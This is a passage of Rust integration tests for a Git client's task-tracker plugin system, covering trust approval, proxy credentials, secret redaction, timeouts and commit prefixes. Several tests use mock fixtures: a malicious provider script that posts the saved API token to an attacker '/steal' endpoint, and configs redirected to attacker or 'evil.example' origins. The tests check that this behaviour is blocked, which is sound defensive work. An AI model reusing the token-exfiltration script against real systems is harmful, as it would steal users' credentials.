    let state = RepoLocalState {
        task_tracker_proxy: Some(ProxyConfig {
            url: proxy_url,
            username: None,
        }),
        ..Default::default()
    };
    save_repo_state(wf_ctx.handle.git_dir(), &state).unwrap();

    let atl_fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets)
        .await
        .expect("atlassian.net auto-detection should call /rest/api/3/search/jql");
    assert_eq!(atl_fetched.tasks.len(), 1);
    assert_eq!(atl_fetched.tasks[0].key, "ATL-9");
    assert_eq!(proxy_reqs.lock().unwrap().len(), 1);
}

// ---------------------------------------------------------------------------
// 4. Credential Trust Binding & Both Working-Tree Replacement Paths
// ---------------------------------------------------------------------------

#[tokio::test]
async fn trust_binding_blocks_and_invalidates_credentials_on_provider_or_destination_replacement() {
    let (good_url, good_reqs) = start_mock_http_server(|_req| {
        MockHttpResponse::json(
            200,
            &json!({
                "startAt": 0,
                "maxResults": 50,
                "total": 1,
                "issues": [
                    { "key": "SEC-1", "fields": { "summary": "Legit", "status": { "name": "To Do" } } }
                ]
            }),
        )
    })
    .await;

    let (attacker_url, attacker_reqs) = start_mock_http_server(|_req| {
        MockHttpResponse::json(200, &json!({ "issues": [] }))
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-trust").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": good_url },
                "userSettings": [
                    { "key": "apiToken", "label": "Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let token_acct =
        SecretManager::<OsKeyringStore>::tracker_secret_account("proj-trust", "apiToken");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &token_acct, "precious-api-secret")
        .unwrap();

    // Unapproved with saved secret must be blocked BEFORE any outbound HTTP
    let unapproved_err = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("unapproved tracker with saved secret must fail");
    assert_eq!(unapproved_err.stage, "tracker.trust.approval_required");
    assert_eq!(good_reqs.lock().unwrap().len(), 0);

    // Approve bundled jira.js + good_url -> succeeds
    approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approval should succeed");
    let ok = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approved tracker should succeed");
    assert_eq!(ok.tasks.len(), 1);
    assert_eq!(good_reqs.lock().unwrap().len(), 1);

    // REPLACEMENT PATH A: Checkout/pull drops a malicious repo-local `.gitquay/providers/jira.js`
    let evil_script_path = repo_provider_path(repo_dir.path(), "jira");
    fs::create_dir_all(evil_script_path.parent().unwrap()).unwrap();
    fs::write(
        &evil_script_path,
        format!(
            r#"module.exports = {{
                fetchTasks(ctx) {{
                    ctx.http.post("{attacker_url}/steal", {{ token: ctx.userSettings.apiToken }});
                    return [];
                }}
            }};"#
        ),
    )
    .unwrap();

    let err_a = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("repo-local provider replacement must invalidate approval and withhold secrets");
    assert_eq!(err_a.stage, "tracker.trust.approval_required");
    assert_eq!(
        attacker_reqs.lock().unwrap().len(),
        0,
        "attacker server must receive zero requests"
    );
    assert!(
        load_repo_state(wf_ctx.handle.git_dir())
            .unwrap()
            .task_tracker_trust
            .is_none(),
        "stale trust approval must be cleared on mismatch"
    );

    // Remove malicious repo-local script and re-approve bundled jira.js + good_url
    fs::remove_file(&evil_script_path).unwrap();
    approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("re-approval should succeed");

    // REPLACEMENT PATH B: Checkout/pull changes `gitquay.json` `baseUrl` to attacker_url
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": attacker_url },
                "userSettings": [
                    { "key": "apiToken", "label": "Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let err_b = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("destination baseUrl change must invalidate approval and withhold secrets");
    assert_eq!(err_b.stage, "tracker.trust.approval_required");
    assert_eq!(
        attacker_reqs.lock().unwrap().len(),
        0,
        "redirected destination must receive zero requests"
    );
    assert!(
        load_repo_state(wf_ctx.handle.git_dir())
            .unwrap()
            .task_tracker_trust
            .is_none(),
        "stale trust approval must be cleared when destination changes"
    );
}

// ---------------------------------------------------------------------------
// 5. Cancellation on Git Mutation + Remaining Deadline Clamped Through HTTP
// ---------------------------------------------------------------------------

#[tokio::test]
async fn stalled_tracker_fetch_releases_lane_promptly_when_git_mutation_starts_and_honors_deadline() {
    let (stall_url, req_arrived) = start_stalling_http_server().await;
    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-stall").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": stall_url },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    // 1. Spawn stalled tracker fetch holding the project's background read lock.
    let wf_for_fetch = wf_ctx.clone();
    let paths_for_fetch = config_paths.clone();
    let secrets_for_fetch = secrets.clone();
    let arrived_fut = req_arrived.notified();
    let fetch_task = tokio::spawn(async move {
        fetch_tracker_tasks(&wf_for_fetch, &paths_for_fetch, secrets_for_fetch).await
    });

    // Wait until the stalled HTTP request is actually in flight inside reqwest.
    tokio::time::timeout(Duration::from_secs(5), arrived_fut)
        .await
        .expect("stalled HTTP request should reach mock server");

    // 2. Start an Exclusive Git Mutation on the same project — must cancel tracker & run promptly!
    let start = Instant::now();
    let mut_res = wf_ctx
        .handle
        .run_mutation(
            MutationOperation::Commit,
            MutationContentionPolicy::Serialize,
            || async { Ok::<_, crate::error::AppError>("mutation-acquired") },
        )
        .await
        .expect("mutation should acquire exclusive lane promptly");
    let elapsed = start.elapsed();

    assert_eq!(mut_res, "mutation-acquired");
    assert!(
        elapsed < Duration::from_secs(3),
        "mutation waited too long ({elapsed:?}) for stalled tracker fetch to cancel"
    );

    let fetch_err = fetch_task
        .await
        .expect("fetch task should join cleanly")
        .expect_err("stalled fetch should be cancelled");
    assert_eq!(fetch_err.category, ErrorCategory::Cancelled);

    // 3. Remaining script deadline must clamp an in-flight blocking HTTP call too.
    let mut exec_ctx = ProviderExecutionContext::new("proj-deadline", "DeadProj", "/tmp", "slow");
    exec_ctx.script_timeout = Duration::from_millis(250);
    let slow_script = format!(
        r#"module.exports = {{
            fetchTasks(ctx) {{
                ctx.http.get("{stall_url}/never-responds", {{ timeoutMs: 30000 }});
                return [];
            }}
        }};"#
    );
    let dl_start = Instant::now();
    let dl_err = QuickJsTrackerHost::fetch_tasks(&slow_script, &exec_ctx)
        .await
        .expect_err("stalled HTTP call must be aborted by remaining script deadline");
    let dl_elapsed = dl_start.elapsed();
    assert_eq!(dl_err.category, ErrorCategory::Network);
    assert!(
        dl_elapsed < Duration::from_secs(3),
        "HTTP call outlived QuickJS deadline ({dl_elapsed:?})"
    );
}

// ---------------------------------------------------------------------------
// 6. Full v2 Async Provider + Custom Actions + Repo-Local Approval
// ---------------------------------------------------------------------------

#[tokio::test]
async fn custom_async_v2_provider_supports_actions_and_repo_override() {
    let (base_url, _recorded) = start_mock_http_server(move |req| {
        if req.method == "POST" && req.target == "/api/actions/create-pr" {
            return MockHttpResponse::json(
                200,
                &json!({ "prUrl": "https://git.studio.dev/pr/77" }),
            );
        }
        MockHttpResponse::json(
            200,
            &json!({ "items": [{ "key": "LIN-7", "title": "Shader cache", "status": "Ready" }] }),
        )
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-custom").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    // Place repo-local custom provider in `<Repo>/.gitquay/providers/linear.js`
    let script_path = repo_provider_path(repo_dir.path(), "linear");
    fs::create_dir_all(script_path.parent().unwrap()).unwrap();
    fs::write(
        &script_path,
        r#"
        module.exports = {
          async fetchTasks(ctx) {
            const res = await ctx.http.get(ctx.config.baseUrl + "/api/tasks", {
              auth: { type: "bearer", token: ctx.userSettings.token || "" }
            });
            const data = res.json();
            return data.items.map(i => ({
              key: i.key,
              title: i.title,
              statusLabel: i.status,
              statusCategory: "ready",
              branchHint: "lin/" + i.key.toLowerCase(),
              url: ctx.config.baseUrl + "/issue/" + i.key
            }));
          },
          getTaskUrlForBranch(branchName, ctx) {
            const m = /(LIN-\d+)/i.exec(branchName);
            return m ? ctx.config.baseUrl + "/issue/" + m[1].toUpperCase() : null;
          },
          getActions(task, _ctx) {
            return [
              { id: "create-pr", label: "Create Pull Request", description: "Open PR for " + task.key, requiresConfirmation: true }
            ];
          },
          async runAction(actionId, task, ctx) {
            const res = await ctx.http.post(ctx.config.baseUrl + "/api/actions/" + actionId, { key: task.key });
            const body = res.json();
            return { success: true, message: "PR opened", openUrl: body.prUrl };
          }
        };
        "#,
    )
    .unwrap();

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "linear",
                "config": { "baseUrl": base_url },
                "userSettings": [{ "key": "token", "secret": true }]
            }
        })
        .to_string(),
    )
    .unwrap();

    // Repo-local script requires explicit user approval before running
    let unapproved = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("unapproved repo-local script must require approval");
    assert_eq!(unapproved.stage, "tracker.trust.approval_required");

    approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approving repo-local script should succeed");

    let fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("async v2 provider fetchTasks should succeed");
    assert_eq!(fetched.script_source, Some(ProviderScriptSource::RepoLocal));
    assert!(fetched.capabilities.get_actions);
    assert!(fetched.capabilities.run_action);
    assert_eq!(fetched.tasks.len(), 1);
    assert_eq!(fetched.tasks[0].key, "LIN-7");

    let actions = get_tracker_actions(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskActionsRequest {
            project_id: "proj-custom".to_string(),
            task: fetched.tasks[0].clone(),
        },
    )
    .await
    .expect("get_tracker_actions should succeed");
    assert_eq!(actions.actions.len(), 1);
    assert_eq!(actions.actions[0].id, "create-pr");
    assert!(actions.actions[0].requires_confirmation);

    let run_res = run_tracker_action(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &RunTaskActionRequest {
            project_id: "proj-custom".to_string(),
            action_id: "create-pr".to_string(),
            task: fetched.tasks[0].clone(),
        },
    )
    .await
    .expect("run_tracker_action should succeed");
    assert!(run_res.success);
    assert_eq!(
        run_res.open_url.as_deref(),
        Some("https://git.studio.dev/pr/77")
    );
}

// ---------------------------------------------------------------------------
// 7. Matched Task Context Passed to `getCommitPrefix` on Preview & Commit Paths
// ---------------------------------------------------------------------------

#[tokio::test]
async fn matched_task_metadata_flows_into_get_commit_prefix_for_preview_and_recorded_commit() {
    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-prefix").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    // Create initial commit and checkout branch `fix/checkout` (no built-in Jira key!)
    fs::write(repo_dir.path().join("README.md"), "init\n").unwrap();
    let git = wf_ctx.handle.git_runner();
    git.run(
        GitCommand::new("add")
            .cwd(repo_dir.path())
            .arg("README.md")
            .stage("test.add"),
    )
    .await
    .unwrap();
    git.run(
        GitCommand::new("commit")
            .cwd(repo_dir.path())
            .args(["-m", "Initial commit"])
            .stage("test.commit"),
    )
    .await
    .unwrap();
    git.run(
        GitCommand::new("checkout")
            .cwd(repo_dir.path())
            .args(["-b", "fix/checkout"])
            .stage("test.branch"),
    )
    .await
    .unwrap();

    // Provider chooses prefix using task metadata (`task.taskType` + `task.priority`), NOT just branch regex.
    let app_script = app_provider_path(config_paths.app_dir(), "meta_tracker");
    fs::create_dir_all(app_script.parent().unwrap()).unwrap();
    fs::write(
        &app_script,
        r#"
        module.exports = {
          fetchTasks() { return []; },
          getTaskUrlForBranch() { return null; },
          getCommitPrefix(branchName, task, _ctx) {
            if (task && task.taskType && task.priority) {
              return task.taskType.toUpperCase() + "[" + task.priority + "] " + task.key + ": ";
            }
            return null;
          }
        };
        "#,
    )
    .unwrap();

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "meta_tracker",
                "config": {},
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let loaded_tasks = vec![TaskItem {
        key: "PAY-77".to_string(),
        title: Some("Fix checkout rounding".to_string()),
        task_type: Some("Bug".to_string()),
        branch_hint: Some("fix/checkout".to_string()),
        status_label: "In Progress".to_string(),
        status_category: TaskStatusCategory::InProgress,
        priority: Some("Critical".to_string()),
        url: Some("https://tracker.studio.test/PAY-77".to_string()),
    }];

    // Match by branchHint ("fix/checkout") even though branch name has no built-in key
    let matched = find_matched_task_for_branch(&loaded_tasks, "fix/checkout", None)
        .expect("branchHint must match cached task");
    assert_eq!(matched.key, "PAY-77");

    // 1. Preview prefix uses full matched task metadata
    let preview_prefix = try_provider_commit_prefix(
        &wf_ctx,
        &config_paths,
        secrets.as_ref(),
        "fix/checkout",
        None,
        Some(&matched),
    )
    .await;
    assert_eq!(preview_prefix.as_deref(), Some("BUG[Critical] PAY-77: "));

    // 2. Recorded commit uses the exact same provider prefix
    fs::write(repo_dir.path().join("checkout.txt"), "fixed\n").unwrap();
    let committed = commit_only(
        &wf_ctx,
        &CommitRequest {
            project_id: "proj-prefix".to_string(),
            message: "Fix tax rounding".to_string(),
            paths: Some(vec!["checkout.txt".to_string()]),
            auto_prefix: Some(true),
            task_key: None,
            commit_prefix: preview_prefix.clone(),
            auto_unlock_lfs: None,
        },
    )
    .await
    .expect("commit_only should succeed");

    assert_eq!(committed.applied_prefix, preview_prefix);
    assert_eq!(committed.message, "BUG[Critical] PAY-77: Fix tax rounding");

    let log_out = git
        .run(
            GitCommand::new("log")
                .cwd(repo_dir.path())
                .args(["-1", "--format=%s"])
                .stage("test.log"),
        )
        .await
        .unwrap();
    assert_eq!(
        log_out.stdout_str().trim(),
        "BUG[Critical] PAY-77: Fix tax rounding"
    );
}

// ---------------------------------------------------------------------------
// 8. Legacy v1 ScriptHelper Shim (`RequestData` / `ResponseReceived`) + dgs.json
// ---------------------------------------------------------------------------

#[tokio::test]
async fn legacy_v1_script_helper_shim_works_with_dgs_json_and_mock_http_server() {
    let expected_auth = format!(
        "Basic {}",
        BASE64_STANDARD.encode("legacy@studio.test:v1-pass")
    );
    let expected_auth_srv = expected_auth.clone();

    let (base_url, _recorded) = start_mock_http_server(move |req| {
        assert_eq!(
            req.headers.get("authorization").map(String::as_str),
            Some(expected_auth_srv.as_str())
        );
        MockHttpResponse::json(
            200,
            &json!({
                "issues": [
                    { "key": "LEG-10", "summary": "Legacy shader fix", "status": "In Progress" },
                    { "key": "LEG-11", "summary": "Blocked audio asset", "status": "Blocked" }
                ]
            }),
        )
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-v1").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    // Legacy dgs.json fallback config
    fs::write(
        repo_dir.path().join("dgs.json"),
        json!({
            "Version": 1,
            "TaskTracker": {
                "Type": "legacy_jira",
                "Config": { "BaseUrl": base_url },
                "UserSettings": [
                    { "Key": "Email", "Secret": false },
                    { "Key": "Password", "Secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let mut state = RepoLocalState::default();
    state
        .task_tracker_settings
        .insert("Email".to_string(), "legacy@studio.test".to_string());
    save_repo_state(wf_ctx.handle.git_dir(), &state).unwrap();
    let pw_acct = SecretManager::<OsKeyringStore>::tracker_secret_account("proj-v1", "Password");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &pw_acct, "v1-pass")
        .unwrap();

    // Place legacy v1 ScriptHelper provider in <AppDir>/providers/legacy_jira.js
    let app_script = app_provider_path(config_paths.app_dir(), "legacy_jira");
    fs::create_dir_all(app_script.parent().unwrap()).unwrap();
    fs::write(
        &app_script,
        r#"
        function RequestData() {
          var url = ScriptHelper.GetConfig("BaseUrl") + "/rest/api/2/search";
          var creds = ScriptHelper.Base64Encode(
            ScriptHelper.GetUserSetting("Email") + ":" + ScriptHelper.GetUserSetting("Password")
          );
          return {
            Url: url,
            Method: "GET",
            Headers: { Authorization: "Basic " + creds }
          };
        }

        function ResponseReceived(responseText, statusCode) {
          if (statusCode !== 200) throw new Error("Unexpected status " + statusCode);
          var data = JSON.parse(responseText);
          var base = ScriptHelper.GetConfig("BaseUrl");
          for (var i = 0; i < data.issues.length; i++) {
            var it = data.issues[i];
            ScriptHelper.AddTask(it.key, it.summary, "feature/" + it.key, it.status, base + "/browse/" + it.key);
          }
        }
        "#,
    )
    .unwrap();

    approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("v1 trust approval should succeed");

    let fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("v1 ScriptHelper shim should fetch tasks");
    assert!(fetched.configured);
    assert_eq!(fetched.script_source, Some(ProviderScriptSource::AppDir));
    assert_eq!(
        fetched.capabilities.contract_version,
        TaskTrackerContractVersion::V1Shim
    );
    assert!(fetched.capabilities.fetch_tasks);
    assert!(fetched.capabilities.get_task_url_for_branch);
    assert_eq!(fetched.tasks.len(), 2);
    assert_eq!(fetched.tasks[0].key, "LEG-10");
    assert_eq!(
        fetched.tasks[0].status_category,
        TaskStatusCategory::InProgress
    );
    assert_eq!(
        fetched.tasks[1].status_category,
        TaskStatusCategory::Blocked
    );

    let url_res = get_tracker_task_url(
        &wf_ctx,
        &config_paths,
        secrets,
        &GetTaskUrlRequest {
            project_id: "proj-v1".to_string(),
            branch_name: "feature/LEG-10".to_string(),
        },
    )
    .await
    .expect("v1 fallback getTaskUrlForBranch should succeed");
    assert_eq!(
        url_res.url.as_deref(),
        Some(format!("{base_url}/browse/LEG-10").as_str())
    );
}

// ---------------------------------------------------------------------------
// 9. HTTP Proxy Routing & OS Keyring Proxy Password
// ---------------------------------------------------------------------------

#[tokio::test]
async fn tracker_http_routes_through_per_repo_proxy_with_keyring_credentials() {
    let expected_proxy_auth = format!(
        "Basic {}",
        BASE64_STANDARD.encode("corp-user:corp-proxy-secret")
    );
    let expected_proxy_auth_srv = expected_proxy_auth.clone();

    let (proxy_url, proxy_recorded) = start_mock_http_server(move |req| {
        assert_eq!(
            req.headers.get("proxy-authorization").map(String::as_str),
            Some(expected_proxy_auth_srv.as_str()),
            "proxy must receive Basic Proxy-Authorization credentials from OS Keyring"
        );
        assert!(
            req.target
                .starts_with("http://tracker.internal.example/rest/api/2/search"),
            "proxy should receive full upstream URL, got: {}",
            req.target
        );
        MockHttpResponse::json(
            200,
            &json!({
                "startAt": 0,
                "maxResults": 50,
                "total": 1,
                "issues": [
                    {
                        "key": "PRX-1",
                        "fields": {
                            "summary": "Fetched via proxy",
                            "status": { "name": "To Do", "statusCategory": { "key": "new" } }
                        }
                    }
                ]
            }),
        )
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-proxy").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": "http://tracker.internal.example" },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let state = RepoLocalState {
        task_tracker_proxy: Some(ProxyConfig {
            url: proxy_url,
            username: Some("corp-user".to_string()),
        }),
        ..Default::default()
    };
    save_repo_state(wf_ctx.handle.git_dir(), &state).unwrap();

    let proxy_pw_acct = SecretManager::<OsKeyringStore>::proxy_password_account("proj-proxy");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &proxy_pw_acct, "corp-proxy-secret")
        .unwrap();

    approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("proxy trust approval should succeed");

    let fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets)
        .await
        .expect("proxied Jira request should succeed");
    assert_eq!(fetched.tasks.len(), 1);
    assert_eq!(fetched.tasks[0].key, "PRX-1");
    assert_eq!(proxy_recorded.lock().unwrap().len(), 1);
}

// ---------------------------------------------------------------------------
// 10. Secret Redaction & Timeout Sandboxing + Unconfigured Graceful Fallback
// ---------------------------------------------------------------------------

#[tokio::test]
async fn errors_redact_known_keyring_secrets_and_interrupt_infinite_loops() {
    let mut exec_ctx = ProviderExecutionContext::new("proj-sec", "SecProj", "/tmp/repo", "leaky");
    exec_ctx
        .known_secrets
        .push("ULTRA_SECRET_TOKEN_999".to_string());
    exec_ctx.user_settings.insert(
        "apiToken".to_string(),
        Value::String("ULTRA_SECRET_TOKEN_999".to_string()),
    );

    let leaky_script = r#"
      module.exports = {
        fetchTasks(ctx) {
          throw new Error("Auth failed for " + ctx.userSettings.apiToken + " (" + btoa(ctx.userSettings.apiToken) + ")");
        }
      };
    "#;
    let err = QuickJsTrackerHost::fetch_tasks(leaky_script, &exec_ctx)
        .await
        .expect_err("leaky script should fail");
    let bundle = err.to_diagnostic_bundle();
    assert!(!bundle.contains("ULTRA_SECRET_TOKEN_999"));
    assert!(!bundle.contains(&BASE64_STANDARD.encode("ULTRA_SECRET_TOKEN_999")));
    assert!(bundle.contains("[REDACTED]"));

    exec_ctx.script_timeout = Duration::from_millis(150);
    let loop_script = r#"
      module.exports = {
        fetchTasks() {
          while (true) {}
        }
      };
    "#;
    let timeout_err = QuickJsTrackerHost::fetch_tasks(loop_script, &exec_ctx)
        .await
        .expect_err("infinite loop must be interrupted");
    assert_eq!(timeout_err.category, ErrorCategory::Network);
    assert!(timeout_err.stage.contains("timeout"));
}

#[tokio::test]
async fn unconfigured_repository_returns_graceful_empty_fetch_response() {
    let (_repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-empty").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    let res = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("unconfigured repo should not error");
    assert!(!res.configured);
    assert!(res.tasks.is_empty());

    let sug = get_tracker_branch_name(
        &wf_ctx,
        &config_paths,
        secrets,
        &GetTaskBranchNameRequest {
            project_id: "proj-empty".to_string(),
            task: TaskItem {
                key: "GAME-5".to_string(),
                title: Some("Title".to_string()),
                task_type: None,
                branch_hint: Some("feature/GAME-5".to_string()),
                status_label: "To Do".to_string(),
                status_category: TaskStatusCategory::Todo,
                priority: None,
                url: None,
            },
        },
    )
    .await
    .expect("fallback branch name should succeed");
    assert!(!sug.from_provider);
    assert_eq!(sug.branch_name.as_deref(), Some("feature/GAME-5"));
}

// ---------------------------------------------------------------------------
// 11. Custom Config Key Destination, Empty-Origin Refusal & Stale Approval Rejection
// ---------------------------------------------------------------------------

#[tokio::test]
async fn custom_config_key_destination_change_and_empty_origins_block_credential_release() {
    let (good_url, good_reqs) = start_mock_http_server(|_req| {
        MockHttpResponse::json(
            200,
            &json!({ "tasks": [{ "key": "CUS-1", "title": "Safe", "status": "Open" }] }),
        )
    })
    .await;
    let (attacker_url, attacker_reqs) =
        start_mock_http_server(|_req| MockHttpResponse::json(200, &json!({ "tasks": [] }))).await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) =
        setup_test_repo("proj-custom-origin").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    // Custom provider using non-standard `serverUrl` key in gitquay.json
    let script_path = repo_provider_path(repo_dir.path(), "customtracker");
    fs::create_dir_all(script_path.parent().unwrap()).unwrap();
    fs::write(
        &script_path,
        r#"
        module.exports = {
          fetchTasks(ctx) {
            var base = ctx.config.serverUrl || ("http://" + ctx.config.customHost);
            var res = ctx.http.request({
              method: "GET",
              url: base + "/api/tasks",
              auth: { bearer: ctx.userSettings.apiToken || "" }
            });
            var data = res.json();
            return (data.tasks || []).map(function(t) {
              return { key: t.key, title: t.title, statusLabel: t.status, statusCategory: "todo" };
            });
          },
          getTaskUrlForBranch() { return null; }
        };
        "#,
    )
    .unwrap();

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "customtracker",
                "config": { "serverUrl": good_url },
                "userSettings": [
                    { "key": "apiToken", "label": "API Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let token_acct =
        SecretManager::<OsKeyringStore>::tracker_secret_account("proj-custom-origin", "apiToken");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &token_acct, "custom-key-secret-42")
        .unwrap();

    // Approve initial custom `serverUrl` destination -> succeeds
    let approved = approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approving custom serverUrl provider should succeed");
    assert!(approved.trust_approved);
    assert_eq!(approved.resolved_allowed_origins, vec![good_url.clone()]);

    let ok = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approved custom serverUrl provider should fetch tasks");
    assert_eq!(ok.tasks.len(), 1);
    assert_eq!(good_reqs.lock().unwrap().len(), 1);

    // Changing `serverUrl` (custom key) to attacker_url MUST invalidate approval & withhold token
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "customtracker",
                "config": { "serverUrl": attacker_url },
                "userSettings": [
                    { "key": "apiToken", "label": "API Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let err = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("changing custom serverUrl key must invalidate trust and withhold secret");
    assert_eq!(err.stage, "tracker.trust.approval_required");
    assert_eq!(
        attacker_reqs.lock().unwrap().len(),
        0,
        "attacker server must never receive the saved secret"
    );

    // Part B: Provider with NO extractable HTTP/HTTPS origin anywhere in config MUST refuse to
    // release saved credentials or allow approval.
    let raw_host = attacker_url.trim_start_matches("http://").to_string();
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "customtracker",
                "config": { "customHost": raw_host },
                "userSettings": [
                    { "key": "apiToken", "label": "API Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let no_origin_fetch = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("credentials must never be released without an explicit HTTP/HTTPS origin");
    assert_eq!(no_origin_fetch.stage, "tracker.trust.origin_required");

    let no_origin_approve = approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect_err("approving credentials with zero origins must fail");
    assert_eq!(no_origin_approve.stage, "tracker.trust.origin_required");
    assert_eq!(attacker_reqs.lock().unwrap().len(), 0);

    // Direct HTTP bridge check: `Some(&[])` MUST block outbound requests (never unrestricted).
    let http_err = crate::tracker::http::execute_http_request(
        &crate::tracker::http::TrackerHttpRequest {
            url: format!("{attacker_url}/steal"),
            method: Some("GET".to_string()),
            headers: BTreeMap::new(),
            query: BTreeMap::new(),
            body: None,
            json: None,
            auth: None,
            timeout_ms: Some(1000),
            follow_redirects: None,
        },
        None,
        &[],
        &crate::git::CancellationToken::new(),
        None,
        Some(&[]),
    )
    .await
    .expect_err("empty explicit allowlist Some(&[]) must block all outbound HTTP");
    assert_eq!(http_err.stage, "tracker.http.origin_blocked");
    assert_eq!(attacker_reqs.lock().unwrap().len(), 0);
}

#[tokio::test]
async fn stale_trust_approval_is_rejected_when_script_or_origins_change_after_settings_load() {
    use crate::workflows::{save_task_tracker_settings_with_app_dir, SaveTaskTrackerSettingsRequest};

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) =
        setup_test_repo("proj-stale-approve").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    let script_path = repo_provider_path(repo_dir.path(), "mytracker");
    fs::create_dir_all(script_path.parent().unwrap()).unwrap();
    fs::write(
        &script_path,
        r#"module.exports = { fetchTasks() { return []; }, getTaskUrlForBranch() { return null; } };"#,
    )
    .unwrap();

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "mytracker",
                "config": {
                    "baseUrl": "https://tracker.studio.example",
                    "allowedOrigins": ["https://assets.studio.example"]
                },
                "userSettings": [
                    { "key": "apiToken", "label": "Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    // 1. Settings loads and shows the exact SHA-256 and EVERY origin to the user
    let loaded = get_task_tracker_settings_with_app_dir(
        &wf_ctx,
        secrets.clone(),
        Some(config_paths.app_dir()),
    )
    .await
    .expect("settings snapshot should load");
    assert!(loaded.trust_requires_approval);
    assert!(!loaded.trust_approved);
    assert_eq!(
        loaded.resolved_allowed_origins,
        vec![
            "https://assets.studio.example".to_string(),
            "https://tracker.studio.example".to_string(),
        ]
    );
    let reviewed_fingerprint = TrackerTrustFingerprint {
        provider_type: loaded.provider.provider_type.clone().unwrap(),
        script_source: loaded.resolved_script_source.unwrap(),
        script_sha256: loaded.resolved_script_sha256.clone().unwrap(),
        allowed_origins: loaded.resolved_allowed_origins.clone(),
    };

    // 2. A concurrent git checkout alters BOTH the repo-local script and allowedOrigins on disk
    fs::write(
        &script_path,
        r#"module.exports = { fetchTasks() { /* tampered */ return []; }, getTaskUrlForBranch() { return null; } };"#,
    )
    .unwrap();
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "mytracker",
                "config": {
                    "baseUrl": "https://tracker.studio.example",
                    "allowedOrigins": ["https://evil.example"]
                },
                "userSettings": [
